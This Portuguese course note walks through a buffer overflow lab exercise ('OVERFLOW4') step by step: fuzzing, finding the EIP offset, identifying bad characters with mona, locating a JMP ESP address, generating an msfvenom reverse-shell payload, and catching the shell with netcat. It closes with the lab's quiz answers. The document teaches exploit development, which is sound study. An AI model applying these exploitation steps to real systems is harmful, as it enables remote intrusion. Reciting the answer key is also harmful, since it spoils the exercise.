---
tipo: curso
notion_id: 1c3b843c69aa811d930ef1c1bf67dc72
fonte_url: https://app.notion.com/p/1c3b843c69aa811d930ef1c1bf67dc72
titulo_original: Overflow 4
caminho_original:
- GDS Defence
- Cursos
- Buffer Overflow
- Métodos de Buffer Overflow
tags_originais: []
ultima_edicao_origem: '2025-03-27T17:39:22.964Z'
tags:
- area/seguranca-de-aplicacoes-e-produtos
- tipo/curso
- origem/gds-defence
- estudo/aula
- tema/seguranca-de-memoria
estado_importacao: completa
fonte_exportacao: 99 - Anexos/GDS Defence/Conteúdo/Cursos/Cursos/Buffer Overflow/Métodos de Buffer Overflow/Overflow 4 1c3b843c69aa811d930ef1c1bf67dc72.md
cobertura_conteudo: completa
responsavel: gds_area_08
estado_pendencia: sem_pendencias_identificadas
pendencias: []
papel_estudo: aula
curso: Buffer Overflow
modulo: Aulas e materiais
---
# Overflow 4

[[08 - Segurança de aplicações e produtos/Cursos/Buffer Overflow/00 - Curso - Buffer Overflow#Aulas e materiais|Buffer Overflow]]

# OVERFLOW4

[[99 - Anexos/GDS Defence/attachments/fa8cb34a-3d3e-484a-b007-b561e4133d66/exploit.py|exploit.py]]

[[99 - Anexos/GDS Defence/attachments/1742c706-7815-49fd-ae48-5891961c49b4/fuzzer.py|fuzzer.py]]

## Configuração do Mona

```arduino
!mona config -set workingfolder C:\mona\%p
```

## Fuzzing

```ruby
user@arch:~/cyber/thm/bufferoverflowprep/OVERFLOW 4$ ./fuzzer.py
Fuzzing with 100 bytes
Fuzzing with 200 bytes
...
Fuzzing with 2100 bytes
Fuzzing crashed at 2100 bytes
```

## Controle do EIP

```ruby
user@arch:~/cyber/thm/bufferoverflowprep/OVERFLOW 4$ cyclic 2500
aaaabaaacaaadaaaeaaafaaagaaahaaaiaaajaaakaaalaaamaaanaaaoaaapaaaqaaaraaasaaataaauaaavaaawaaaxaaayaaazaabbaabcaabdaabeaabfaabgaabhaabiaabjaabkaablaabmaabnaaboaabpaabqaabraabsaabtaabuaabvaabwaabxaabyaabzaacbaaccaacdaaceaacfaacgaachaaciaacjaackaaclaacmaacnaacoaacpaacqaacraacsaactaacuaacvaacwaacxaacyaaczaadbaadcaaddaadeaadfaadgaadhaadiaadjaadkaadlaadmaadnaadoaadpaadqaadraadsaadtaaduaadvaadwaadxaadyaadzaaebaaecaaedaaeeaaefaaegaaehaaeiaaejaaekaaelaaemaaenaaeoaaepaaeqaaeraaesaaetaaeuaaevaaewaaexaaeyaaezaafbaafcaafdaafeaaffaafgaafhaafiaafjaafkaaflaafmaafnaafoaafpaafqaafraafsaaftaafuaafvaafwaafxaafyaafzaagbaagcaagdaageaagfaaggaaghaagiaagjaagkaaglaagmaagnaagoaagpaagqaagraagsaagtaaguaagvaagwaagxaagyaagzaahbaahcaahdaaheaahfaahgaahhaahiaahjaahkaahlaahmaahnaahoaahpaahqaahraahsaahtaahuaahvaahwaahxaahyaahzaaibaaicaaidaaieaaifaaigaaihaaiiaaijaaikaailaaimaainaaioaaipaaiqaairaaisaaitaaiuaaivaaiwaaixaaiyaaizaajbaajcaajdaajeaajfaajgaajhaajiaajjaajkaajlaajmaajnaajoaajpaajqaajraajsaajtaajuaajvaajwaajxaajyaajzaakbaakcaakdaakeaakfaakgaakhaakiaakjaakkaaklaakmaaknaakoaakpaakqaakraaksaaktaakuaakvaakwaakxaakyaakzaalbaalcaaldaaleaalfaalgaalhaaliaaljaalkaallaalmaalnaaloaalpaalqaalraalsaaltaaluaalvaalwaalxaalyaalzaambaamcaamdaameaamfaamgaamhaamiaamjaamkaamlaammaamnaamoaampaamqaamraamsaamtaamuaamvaamwaamxaamyaamzaanbaancaandaaneaanfaangaanhaaniaanjaankaanlaanmaannaanoaanpaanqaanraansaantaanuaanvaanwaanxaanyaanzaaobaaocaaodaaoeaaofaaogaaohaaoiaaojaaokaaolaaomaaonaaooaaopaaoqaaoraaosaaotaaouaaovaaowaaoxaaoyaaozaapbaapcaapdaapeaapfaapgaaphaapiaapjaapkaaplaapmaapnaapoaappaapqaapraapsaaptaapuaapvaapwaapxaapyaapzaaqbaaqcaaqdaaqeaaqfaaqgaaqhaaqiaaqjaaqkaaqlaaqmaaqnaaqoaaqpaaqqaaqraaqsaaqtaaquaaqvaaqwaaqxaaqyaaqzaarbaarcaardaareaarfaargaarhaariaarjaarkaarlaarmaarnaaroaarpaarqaarraarsaartaaruaarvaarwaarxaaryaarzaasbaascaasdaaseaasfaasgaashaasiaasjaaskaaslaasmaasnaasoaaspaasqaasraassaastaasuaasvaaswaasxaasyaaszaatbaatcaatdaateaatfaatgaathaatiaatjaatkaatlaatmaatnaatoaatpaatqaatraatsaattaatuaatvaatwaatxaatyaatzaaubaaucaaudaaueaaufaaugaauhaauiaaujaaukaaulaaumaaunaauoaaupaauqaauraausaautaauuaauvaauwaauxaauyaauzaavbaavcaavdaaveaavfaavgaavhaaviaavjaavkaavlaavmaavnaavoaavpaavqaavraavsaavtaavuaavvaavwaavxaavyaavzaawbaawcaawdaaweaawfaawgaawhaawiaawjaawkaawlaawmaawnaawoaawpaawqaawraawsaawtaawuaawvaawwaawxaawyaawzaaxbaaxcaaxdaaxeaaxfaaxgaaxhaaxiaaxjaaxkaaxlaaxmaaxnaaxoaaxpaaxqaaxraaxsaaxtaaxuaaxvaaxwaaxxaaxyaaxzaaybaaycaaydaayeaayfaaygaayhaayiaayjaaykaaylaaymaaynaayoaaypaayqaayraaysaaytaayuaayvaaywaayxaayyaa
```

Erro:

```csharp
Access violation when executing [61687561]
```

Converto para representação ASCII (little endian):

```ruby
user@arch:~/cyber/thm/bufferoverflowprep/OVERFLOW 4$ python -c 'print(bytes.fromhex("61687561")[::-1].decode())'
auha
```

Determino o offset:

```ruby
user@arch:~/cyber/thm/bufferoverflowprep/OVERFLOW 4$ cyclic -l auha
2026
```

Confirmei que o deslocamento do EIP é `2026`.

## Encontrando Caracteres Inválidos

No Immunity Debugger:

```python
!mona bytearray -b "\x00"
```

Na máquina de ataque:

```python
user@arch:~/cyber/thm/bufferoverflowprep/OVERFLOW 4$ python -c '[print("\\x" + "{:02x}".format(x), end="") for x in range(1,256)]'
\x01\x02\x03\x04\x05\x06\x07\x08\x09\x0a\x0b\x0c\x0d\x0e\x0f\x10\x11\x12\x13\x14\x15\x16\x17\x18\x19\x1a\x1b\x1c\x1d\x1e\x1f\x20\x21\x22\x23\x24\x25\x26\x27\x28\x29\x2a\x2b\x2c\x2d\x2e\x2f\x30\x31\x32\x33\x34\x35\x36\x37\x38\x39\x3a\x3b\x3c\x3d\x3e\x3f\x40\x41\x42\x43\x44\x45\x46\x47\x48\x49\x4a\x4b\x4c\x4d\x4e\x4f\x50\x51\x52\x53\x54\x55\x56\x57\x58\x59\x5a\x5b\x5c\x5d\x5e\x5f\x60\x61\x62\x63\x64\x65\x66\x67\x68\x69\x6a\x6b\x6c\x6d\x6e\x6f\x70\x71\x72\x73\x74\x75\x76\x77\x78\x79\x7a\x7b\x7c\x7d\x7e\x7f\x80\x81\x82\x83\x84\x85\x86\x87\x88\x89\x8a\x8b\x8c\x8d\x8e\x8f\x90\x91\x92\x93\x94\x95\x96\x97\x98\x99\x9a\x9b\x9c\x9d\x9e\x9f\xa0\xa1\xa2\xa3\xa4\xa5\xa6\xa7\xa8\xa9\xaa\xab\xac\xad\xae\xaf\xb0\xb1\xb2\xb3\xb4\xb5\xb6\xb7\xb8\xb9\xba\xbb\xbc\xbd\xbe\xbf\xc0\xc1\xc2\xc3\xc4\xc5\xc6\xc7\xc8\xc9\xca\xcb\xcc\xcd\xce\xcf\xd0\xd1\xd2\xd3\xd4\xd5\xd6\xd7\xd8\xd9\xda\xdb\xdc\xdd\xde\xdf\xe0\xe1\xe2\xe3\xe4\xe5\xe6\xe7\xe8\xe9\xea\xeb\xec\xed\xee\xef\xf0\xf1\xf2\xf3\xf4\xf5\xf6\xf7\xf8\xf9\xfa\xfb\xfc\xfd\xfe\xff
```

Adicionei ao `payload` no script `exploit.py` e reexecutei:

```ruby
user@arch:~/cyber/thm/bufferoverflowprep/OVERFLOW 4$ ./exploit.py
Sending evil buffer...
Done!
```

Comparação para encontrar caracteres inválidos:

```python
!mona compare -f C:\mona\oscp\bytearray.bin -a 01A3FA30
```

Resultado:

```yaml
Bad chars: \x00\xa9\xcd\xd4
```

Removo os caracteres inválidos do `payload` e atualizo o Mona:

```python
!mona bytearray -b "\x00\xa9\xcd\xd4"
```

## Encontrando um Ponto de Salto

```arduino
!mona jmp -r esp -cbp "\x00\xa9\xcd\xd4"
```

Endereço encontrado:

```makefile
retn = "\xaf\x11\x50\x62"
```

## Gerando Payload

```ruby
user@arch:~/cyber/thm/bufferoverflowprep/OVERFLOW 4$ msfvenom -p windows/shell_reverse_tcp LHOST=10.6.23.1 LPORT=4444 EXITFUNC=thread -b "\x00\xa9\xcd\xd4" -f c
```

Payload gerado e adicionado ao `exploit.py`.

## Exploração

Configuro o listener:

```yaml
nc -lnvp 4444
```

Executo o exploit:

```ruby
user@arch:~/cyber/thm/bufferoverflowprep/OVERFLOW 4$ ./exploit.py
Sending evil buffer...
Done!
```

Recebo a shell reversa:

```ruby
user@arch:~/cyber/thm/bufferoverflowprep/OVERFLOW 4$ nc -lnvp 4444
Connection from 10.10.175.52:49308
C:\Users\admin\Desktop\vulnerable-apps\oscp>echo PWNED!
PWNED!
```

## Perguntas

Qual é o deslocamento do EIP para OVERFLOW4?

```yaml
2026
```

Na ordem de bytes, quais eram os caracteres inválidos para OVERFLOW4?

```
\x00\xa9\xcd\xd4
```
